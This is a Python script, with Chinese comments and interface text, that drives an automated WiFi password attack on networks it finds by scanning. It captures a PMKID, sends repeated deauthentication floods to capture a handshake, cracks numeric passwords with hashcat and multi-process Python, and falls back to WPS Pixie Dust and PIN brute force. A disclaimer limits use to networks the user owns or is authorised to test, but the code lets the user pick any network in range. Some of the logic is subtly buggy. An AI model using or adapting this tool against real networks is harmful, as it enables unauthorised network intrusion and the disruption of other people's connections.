#!/usr/bin/env python3
"""
WiFi Security Tester - Main Entry v2.1
=====================================
增强版主程序：
  - PMKID 攻击（路由器主动发送，无需客户端）
  - 握手包捕获强化（信道锁定 + 多次 deauth）
  - hashcat + 纯 Python 双轨破解
  - 常见数字模式库（手机号、生日、连号等）支持 6-12 位
  - 多进程 CPU 破解
  - 渐进式多长度破解策略

⚠️  仅测试您拥有或已获得书面授权的网络 ⚠️
"""

import sys
import os

if sys.platform == "win32":
    print("=" * 65)
    print("  [!] 此工具需要在 Linux 环境下运行")
    print("  [!] 推荐: Kali Linux / WSL2 + 外置 USB 无线网卡")
    print("=" * 65)
    sys.exit(1)

import time
import argparse
import subprocess
from pathlib import Path

# Import modules
from wifi_tester import (
    LinuxInterface, NetworkScanner, HandshakeCapture,
    ResultReporter, AttackResult, Network, Color
)
from handshake_crack import HandshakeCracker, HandshakeData
from wps_attack import WPSScanner, PixieDustAttack, WPSPinBruteforce


# ─── Banner ────────────────────────────────────────────────────────────────────

BANNER = r"""
  ███╗   ██╗███████╗██╗  ██╗██╗   ██╗███████╗
  ████╗  ██║██╔════╝╚██╗██╔╝██║   ██║██╔════╝
  ██╔██╗ ██║█████╗   ╚███╔╝ ██║   ██║███████╗
  ██║╚██╗██║██╔══╝   ██╔██╗ ██║   ██║╚════██║
  ██║ ╚████║███████╗██╔╝ ╚██╗╚██████╔╝███████║
  ╚═╝  ╚═══╝╚══════╝╚═╝   ╚═╝ ╚═════╝ ╚══════╝
            ░▒▓ 家庭 WiFi 安全渗透测试工具 v2.1  ▓▒░
             GPU/CPU Hybrid | PMKID | Multi-Process | 6-12位支持
"""

DISCLAIMER = """
 ╔══════════════════════════════════════════════════════════════════╗
 ║               ⚠️  法律免责声明  ⚠️                            ║
 ╠══════════════════════════════════════════════════════════════════╣
 ║  本工具仅用于测试您拥有或已获得书面授权的家庭 WiFi 网络        ║
 ║  未经授权入侵他人网络在大多数国家属于违法行为，可能构成犯罪     ║
 ║  使用本工具即表示您同意承担全部责任                            ║
 ║  测试完成后请：关闭 WPS、使用强密码、定期更换密码              ║
 ╚══════════════════════════════════════════════════════════════════╝
"""


def print_banner():
    for line in BANNER.splitlines():
        sys.stdout.write(f"{Color.c(Color.CYAN, line)}\n")
    sys.stdout.write(f"\n{Color.c(Color.YELLOW, DISCLAIMER)}\n")


# ─── Environment Check ─────────────────────────────────────────────────────────

def check_environment() -> dict:
    print(f"\n{Color.c(Color.BOLD, '═══ 环境检查 ═══')}")
    checker = LinuxInterface()
    tools = checker.check_tools()

    print(f"  [{Color.c(Color.GREEN, '✓')}] 无线网卡: {Color.c(Color.CYAN, checker.interface)}")
    print(f"  [{Color.c(Color.GREEN, '✓')}] 核心工具:")

    required = {
        "airmon-ng": "监听模式控制",
        "airodump-ng": "网络扫描+握手捕获",
        "aireplay-ng": "Deauth 攻击",
        "wash": "WPS 扫描",
        "reaver": "WPS 攻击",
    }
    optional = {
        "hashcat": "GPU 加速破解 [推荐]",
        "hcxpcaptool": "PMKID 提取 [推荐]",
        "cowpatty": "握手包验证",
        "tshark": "EAPOL 数据解析",
        "wpaclean": "握手包清理",
    }

    missing_req = []
    for tool, desc in required.items():
        icon = Color.c(Color.GREEN, "✓") if tools.get(tool) else Color.c(Color.RED, "✗")
        print(f"    {icon} {tool:<18} {desc}")
        if not tools.get(tool):
            missing_req.append(tool)

    print(f"\n  [{Color.c(Color.YELLOW, '~')}] 可选工具:")
    for tool, desc in optional.items():
        icon = Color.c(Color.GREEN, "✓") if tools.get(tool) else Color.c(Color.YELLOW, "✗")
        status = "已安装" if tools.get(tool) else "未安装"
        print(f"    {icon} {tool:<18} {desc} ({status})")

    if missing_req:
        print(f"\n  {Color.c(Color.RED, '⚠️  缺少必需工具:')} {', '.join(missing_req)}")
        print(f"  安装命令: {Color.c(Color.YELLOW, 'sudo apt install ' + ' '.join(missing_req))}")
        return {"ok": False, "tools": tools}

    if not tools.get("hashcat"):
        print(f"\n  {Color.c(Color.YELLOW, '💡 提示:')} 安装 hashcat 可获得 1000x+ 加速")
        print(f"  {Color.c(Color.YELLOW, '  wget https://hashcat.net/files/hashcat-6.2.6.7z && 7z x hashcat-6.2.6.7z && sudo cp hashcat /usr/local/bin/')}")

    if not tools.get("hcxpcaptool"):
        print(f"\n  {Color.c(Color.YELLOW, '💡 提示:')} 安装 hcxtools 以支持 PMKID 攻击")
        print(f"  {Color.c(Color.YELLOW, '  sudo apt install hcxtools')}")

    return {"ok": True, "tools": tools}


# ─── Auto-Crack Pipeline ───────────────────────────────────────────────────────

def run_auto_crack(interface: LinuxInterface, target: Network,
                   reporter: ResultReporter,
                   min_len: int = 6, max_len: int = 12):
    """
    全自动渗透测试流程：
    1. PMKID 捕获（无需客户端）
    2. 握手包捕获（强制客户端重连）
    3. hashcat PMKID 破解
    4. 握手包 hashcat 破解（支持6-12位渐进式）
    5. Python 模式库破解
    6. Python 多进程穷举
    7. WPS PIN 破解（备选）
    """
    print(f"\n{'═'*60}")
    print(f"  全自动渗透测试流程")
    print(f"{'═'*60}")
    print(f"  目标: {Color.c(Color.CYAN, target.essid)} ({target.bssid})")
    print(f"  信道: {target.channel}")
    print(f"  加密: {target.encryption}")
    print(f"  WPS:  {'开启' if target.wps_enabled else '关闭'}")
    print()

    interface.enable_monitor()
    interface.set_channel(target.channel)

    capturer = HandshakeCapture(interface, target.bssid, target.channel, target.essid)
    cracker = HandshakeCracker()
    cap_file = capturer.cap_file  # 提取供后续使用

    # ─── 阶段 1: PMKID 捕获 ───────────────────────────────────────────────
    print(f"\n{Color.c(Color.BOLD, '━━ 阶段 1: PMKID 捕获 (无需客户端) ━━')}")
    pmkid_ok = False
    handshake_ok = False

    # 等待 PMKID（路由器每 60s 发送一次）
    print(f"  [*] 等待 PMKID 响应（最多 60s）...")
    for i in range(12):
        time.sleep(5)
        if capturer._check_pmkid():
            pmkid_ok = True
            print(f"  [+] {Color.c(Color.GREEN, '★ PMKID 捕获成功！')}")
            break
        print(f"  [*] 等待中... {5*(i+1)}s / 60s   ", end="\r")

    if not pmkid_ok:
        # 尝试触发 PMKID
        print(f"  [*] 主动触发 PMKID...")
        subprocess.run([
            "aireplay-ng", "--fakeauth", "0",
            "-a", target.bssid,
            "-h", _get_mac(interface.monitor_if),
            interface.monitor_if
        ], capture_output=True, stderr=subprocess.DEVNULL)
        time.sleep(10)
        if capturer._check_pmkid():
            pmkid_ok = True
            print(f"  [+] {Color.c(Color.GREEN, '★ PMKID 捕获成功！')}")

    # ─── 阶段 2: 握手包捕获 ───────────────────────────────────────────────
    print(f"\n{Color.c(Color.BOLD, '━━ 阶段 2: WPA 握手包捕获 (需要客户端) ━━')}")

    # 启动 airodump 持续捕获（文件名与 HandshakeCapture 一致）
    handshake_out = f"capture_{target.bssid.replace(':', '')}"
    sniff = subprocess.Popen([
        "airodump-ng", interface.monitor_if,
        "--bssid", target.bssid,
        "-c", str(target.channel),
        "-w", handshake_out,
        "--output-format", "pcap,csv",
        "--essid", target.essid,
    ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    # 每 10 秒 deauth 一次
    for wave in range(6):
        time.sleep(10)
        print(f"  [*] 第 {wave+1} 次 Deauth...")
        subprocess.run([
            "aireplay-ng", "--deauth", "10",
            "-a", target.bssid,
            interface.monitor_if
        ], capture_output=True, stderr=subprocess.DEVNULL)

        if capturer._check_handshake():
            handshake_ok = True
            print(f"  [+] {Color.c(Color.GREEN, '★ 握手包捕获成功！')}")
            break

    sniff.terminate()
    sniff.wait()

    # ─── 阶段 3: hashcat 破解（支持6-12位渐进式）─────────────────────
    print(f"\n{Color.c(Color.BOLD, f'━━ 阶段 3: hashcat GPU 破解 ({min_len}-{max_len}位) ━━')}")

    # 优先破解 PMKID（最快）
    if pmkid_ok:
        print(f"\n  [*] 正在定位 PMKID 文件...")
        pmkid_files = list(Path(".").glob("*.16800"))
        if not pmkid_files:
            pmkid_files = list(Path(".").glob(f"{capturer.pmkid_file}"))

        if pmkid_files:
            print(f"  [+] 找到 PMKID 文件: {pmkid_files[0].name}")
            ok, pwd, elapsed = cracker.crack_with_hashcat(
                str(pmkid_files[0]),
                numeric_only=True,
                min_len=min_len, max_len=max_len
            )
            if ok:
                print_result(reporter, "PMKID Hashcat", target, pwd, elapsed)
                return

    # 破解握手包
    if handshake_ok:
        cap_files = list(Path(".").glob(f"{handshake_out}-*.cap"))
        if cap_files:
            print(f"  [+] 找到握手包: {cap_files[0].name}")
            verify = cracker.verify_capture(str(cap_files[0]), target.bssid)
            print(f"  [*] 验证: 握手{'✓' if verify['has_handshake'] else '✗'} "
                  f"| PMKID{'✓' if verify['has_pmkid'] else '✗'}")

            ok, pwd, elapsed = cracker.crack_with_hashcat(
                str(cap_files[0]),
                numeric_only=True,
                min_len=min_len, max_len=max_len
            )
            if ok:
                print_result(reporter, "WPA Handshake Hashcat", target, pwd, elapsed)
                return

    # ─── 阶段 4: Python 模式库破解 ─────────────────────────────────────────
    print(f"\n{Color.c(Color.BOLD, '━━ 阶段 4: Python 数字模式库破解 ━━')}")

    # 提取握手数据用于 Python 验证
    cap_files = list(Path(".").glob(f"{handshake_out}-*.cap"))
    hs_data = cracker.extract_handshake(str(cap_files[0]), target.bssid, target.essid) \
              if cap_files else None

    if hs_data and hs_data.valid:
        print(f"  [*] 握手数据有效，启用 Python 模式验证")
        print(f"  [*] 验证方式: PMK → PTK → KCK → HMAC-MD5 MIC 比对")
        ok, pwd, elapsed = cracker.crack_with_python(hs_data, min_len, max_len)
        if ok:
            print_result(reporter, "Python Numeric Patterns", target, pwd, elapsed)
            return
    else:
        print(f"  [!] 无法提取握手数据，Python 模式无法验证")
        print(f"  [!] 跳过 Python 破解，请确保 hashcat 已安装")

    # ─── 阶段 5: Python 多进程穷举（最后兜底）────────────────────────
    if not hs_data.valid:
        print(f"\n  [*] 跳过阶段5（无有效握手数据）")

    # ─── 阶段 6: WPS PIN 破解（备选）───────────────────────────────────────
    if target.wps_enabled and not target.wps_locked:
        print(f"\n{Color.c(Color.BOLD, '━━ 阶段 6: WPS PIN 破解 (备选方案) ━━')}")
        pixie = PixieDustAttack(interface.monitor_if)
        result = pixie.run(target.bssid, target.essid)
        if result.success:
            print_result(reporter, "WPS Pixie Dust", target, result.password, result.time_elapsed)
            return
        else:
            bf = WPSPinBruteforce(interface.monitor_if)
            print(f"  [*] 尝试 WPS PIN 穷举 (最多 11000 次)...")
            result = bf.run(target.bssid, target.essid, max_pins=11000)
            if result.success:
                print_result(reporter, "WPS PIN Bruteforce", target, result.password, result.time_elapsed)
                return

    # 全部失败
    print(f"\n  {Color.c(Color.RED, '✗ 所有攻击方法均未成功')}")
    print(f"  可能原因:")
    print(f"  1. 密码不是纯数字")
    print(f"  2. 信号太弱，握手包不完整")
    print(f"  3. 路由器使用了非标准加密")
    print(f"  4. 目标密码超过 8 位")
    reporter.add(AttackResult(
        method="Auto Pipeline", success=False,
        bssid=target.bssid, essid=target.essid,
        error="所有攻击方法均未成功"
    ))
    reporter.save()


def print_result(reporter, method, target, password, elapsed):
    print(f"\n  {Color.c(Color.GREEN, '★' * 25)}")
    print(f"  {Color.c(Color.GREEN, '★  破解成功！ ★')}")
    print(f"  {Color.c(Color.GREEN, '★' * 25)}")
    print(f"  方法:   {Color.c(Color.CYAN, method)}")
    print(f"  SSID:   {target.essid}")
    print(f"  BSSID:  {target.bssid}")
    print(f"  密码:   {Color.c(Color.BOLD + Color.GREEN, password)}")
    print(f"  耗时:   {elapsed:.1f}秒")
    print(f"\n  {Color.c(Color.YELLOW, '⚠️  安全建议:')} 立即更换为强密码！")

    strength_info = HandshakeCracker().estimate_strength(password)
    print(f"  密码强度: {Color.c(strength_info['color'], strength_info['strength'])}")

    reporter.add(AttackResult(
        method=method, success=True,
        bssid=target.bssid, essid=target.essid,
        password=password, time_elapsed=elapsed
    ))
    reporter.save()
    reporter.print_summary()


def _get_mac(interface: str) -> str:
    """获取接口 MAC 地址"""
    r = subprocess.run(["cat", f"/sys/class/net/{interface}/address"],
                      capture_output=True, text=True)
    return r.stdout.strip() or "00:00:00:00:00:00"


# ─── Main ─────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="WiFi 安全渗透测试工具 v2.1",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
示例:
  sudo python3 main.py --check                        # 检查环境
  sudo python3 main.py --scan                        # 扫描网络
  sudo python3 main.py --auto --essid "MyWiFi"      # 全自动攻击指定网络
  sudo python3 main.py --auto --essid "MyWiFi" --min-len 11 --max-len 11  # 仅11位破解
  sudo python3 main.py --pmkid                        # 仅 PMKID 攻击
  sudo python3 main.py --crack capture.cap            # 破解握手包
  sudo python3 main.py --crack capture.cap -l 11      # 仅破解11位数字
  sudo python3 main.py --bench                        # 性能基准测试
        """
    )
    parser.add_argument("--check", action="store_true", help="检查环境")
    parser.add_argument("--scan", action="store_true", help="扫描周围网络")
    parser.add_argument("--auto", action="store_true", help="全自动渗透测试")
    parser.add_argument("--essid", type=str, help="目标 SSID")
    parser.add_argument("--bssid", type=str, help="目标 BSSID")
    parser.add_argument("--channel", type=int, help="目标信道")
    parser.add_argument("--pmkid", action="store_true", help="仅 PMKID 攻击")
    parser.add_argument("--crack", dest="crack_file", type=str, help="破解 cap/pmkid 文件")
    parser.add_argument("--bench", action="store_true", help="CPU 基准测试")
    parser.add_argument("--no-color", action="store_true", help="禁用颜色")
    parser.add_argument("--numeric-only", dest="numeric_only", action="store_true",
                       help="仅破解纯数字密码")
    parser.add_argument("--min-len", dest="min_len", type=int, default=6,
                       help="最小密码长度 (默认 6)")
    parser.add_argument("-l", "--max-len", dest="max_len", type=int, default=12,
                       help="最大密码长度 (默认 12，支持6-12位)")
    args = parser.parse_args()

    if args.no_color:
        Color.disable()

    os.system("clear")
    print_banner()

    env = check_environment()
    if args.check:
        sys.exit(0 if env["ok"] else 1)

    reporter = ResultReporter()
    interface = LinuxInterface()

    # ─── 基准测试 ─────────────────────────────────────────────────────────
    if args.bench:
        print(f"\n{Color.c(Color.BOLD, '═══ CPU 基准测试 ═══')}")
        from handshake_crack import PurePythonCracker
        cracker = PurePythonCracker()
        cracker.benchmark(duration=5)
        return

    # ─── 破解文件 ─────────────────────────────────────────────────────────
    if args.crack_file:
        if not Path(args.crack_file).exists():
            print(f"  {Color.c(Color.RED, '文件不存在: ' + args.crack_file)}")
            return
        print(f"\n{Color.c(Color.BOLD, '═══ 破解文件: ' + args.crack_file)}")
        print(f"  密码长度范围: {args.min_len}-{args.max_len} 位纯数字")
        cracker = HandshakeCracker()
        essid = input("  输入 ESSID (WiFi名称): ").strip() or "Unknown"
        bssid = input("  输入 BSSID (留空): ").strip() or ""
        ok, pwd, t = cracker.crack_numeric_auto(
            essid, args.crack_file,
            min_len=args.min_len, max_len=args.max_len)
        if ok:
            reporter.add(AttackResult(
                method="File Crack", success=True,
                essid=essid, bssid="", password=pwd, time_elapsed=t
            ))
        reporter.save()
        reporter.print_summary()
        return

    # ─── 网络扫描 ──────────────────────────────────────────────────────────
    if args.scan or args.auto or args.essid:
        print(f"\n{Color.c(Color.BOLD, '═══ 网络扫描 ═══')}")
        interface.enable_monitor()
        scanner = NetworkScanner(interface)
        networks = scanner.scan(timeout=15)

        if not networks:
            print(f"\n  {Color.c(Color.YELLOW, '未发现网络，请检查网卡和监听模式')}")
            return

        networks = sorted(networks, key=lambda n: n.rssi, reverse=True)

        print(f"\n{Color.c(Color.BOLD, '═══ 扫描结果 ═══')}")
        print(f"  {'#':<3} {'SSID':<22} {'BSSID':<18} {'Ch':>3} {'信号':<12} "
              f"{'加密':<10} {'WPS':>4}")
        print(f"  {'-'*78}")

        for i, net in enumerate(networks):
            essid = (net.essid or "<Hidden>")[:20].ljust(22)
            signal = "█" * (net.rssi // 10) + "░" * (10 - net.rssi // 10)
            wps_icon = Color.c(Color.RED if net.wps_locked else Color.GREEN,
                             "🔒" if net.wps_locked else "✓")
            print(f"  {i+1:<3} {essid} {net.bssid:<18} {net.channel:>3} "
                  f"{Color.c(Color.GREEN, signal):<12} {net.encryption[:10]:<10} {wps_icon:>4}")

        print(f"\n  找到 {len(networks)} 个网络")

        # ─── 自动攻击 ────────────────────────────────────────────────────
        if args.auto or args.essid:
            target = None
            if args.essid:
                for n in networks:
                    if n.essid == args.essid:
                        target = n
                        break
                if not target and args.bssid:
                    for n in networks:
                        if n.bssid == args.bssid:
                            target = n
                            break
                if not target:
                    print(f"  {Color.c(Color.RED, '未找到网络: ' + args.essid)}")
                    return
            else:
                sel = input(f"\n  选择目标编号 (1-{len(networks)}): ").strip()
                if not sel.isdigit() or not (1 <= int(sel) <= len(networks)):
                    print("  无效选择")
                    return
                target = networks[int(sel) - 1]

            run_auto_crack(interface, target, reporter,
                           min_len=args.min_len, max_len=args.max_len)
            return

    # ─── 交互模式 ─────────────────────────────────────────────────────────
    while True:
        print(f"\n{Color.c(Color.BOLD, '═══ 主菜单 ═══')}")
        print(f"  {Color.c(Color.GREEN, '1.')} 网络扫描")
        print(f"  {Color.c(Color.CYAN, '2.')} 全自动渗透测试")
        print(f"  {Color.c(Color.MAGENTA,'3.')} PMKID 攻击（无需客户端）")
        print(f"  {Color.c(Color.RED, '4.')} WPS 安全检测")
        print(f"  {Color.c(Color.YELLOW,'5.')} 破解已捕获的握手包/PMKID 文件")
        print(f"  {Color.c(Color.BLUE, '6.')} 查看测试报告")
        print(f"  {Color.c(Color.WHITE,'0.')} 退出")
        print()

        choice = input(f"  {Color.c(Color.BOLD, '选择操作 (0-6):')} ").strip()
        if choice == "1":
            networks = scanner.scan(timeout=15) if 'scanner' in dir() else NetworkScanner(interface).scan(timeout=15)
        elif choice == "2":
            if 'networks' not in dir() or not networks:
                print(f"  {Color.c(Color.YELLOW, '请先进行网络扫描')}")
                continue
            for i, n in enumerate(networks):
                print(f"  {i+1}. {n.essid or '<Hidden>'} ({n.bssid}) Ch{n.channel}")
            sel = input(f"  选择目标 (1-{len(networks)}): ").strip()
            if sel.isdigit() and 1 <= int(sel) <= len(networks):
                run_auto_crack(interface, networks[int(sel)-1], reporter,
                               min_len=args.min_len, max_len=args.max_len)
        elif choice == "3":
            if 'networks' not in dir() or not networks:
                networks = NetworkScanner(interface).scan(timeout=15)
            for i, n in enumerate(networks):
                print(f"  {i+1}. {n.essid or '<Hidden>'} ({n.bssid})")
            sel = input(f"  选择目标: ").strip()
            if sel.isdigit() and 1 <= int(sel) <= len(networks):
                target = networks[int(sel)-1]
                interface.enable_monitor()
                interface.set_channel(target.channel)
                capturer = HandshakeCapture(interface, target.bssid, target.channel, target.essid)
                print(f"  [*] 等待 PMKID...")
                for i in range(12):
                    time.sleep(5)
                    if capturer._check_pmkid():
                        print(f"  [+] PMKID 捕获成功！")
                        pmkid_files = list(Path(".").glob("*.16800"))
                        if pmkid_files:
                            cracker = HandshakeCracker()
                            ok, pwd, t = cracker.crack_with_hashcat(str(pmkid_files[0]), numeric_only=True)
                            if ok:
                                print_result(reporter, "PMKID", target, pwd, t)
                        break
                    print(f"  [*] 等待中... {5*(i+1)}s    ", end="\r")
        elif choice == "4":
            from wps_attack import WPSScanner
            interface.enable_monitor()
            ws = WPSScanner(interface.monitor_if)
            nets = ws.scan()
            for n in nets:
                print(f"  {n['essid']} | {n['bssid']} | WPS {'锁定' if n['wps_locked'] else '正常'}")
        elif choice == "5":
            f = input("  输入文件路径: ").strip()
            if Path(f).exists():
                e = input("  ESSID: ").strip() or "Unknown"
                cracker = HandshakeCracker()
                cracker.crack_numeric_auto(e, f)
            else:
                print(f"  {Color.c(Color.RED, '文件不存在')}")
        elif choice == "6":
            reporter.print_summary()
        elif choice == "0":
            interface.disable_monitor()
            print(f"\n  {Color.c(Color.CYAN, '再见！')}")
            break
        else:
            print(f"  {Color.c(Color.RED, '无效选择')}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n  {Color.c(Color.YELLOW, '已退出')}")
        sys.exit(0)
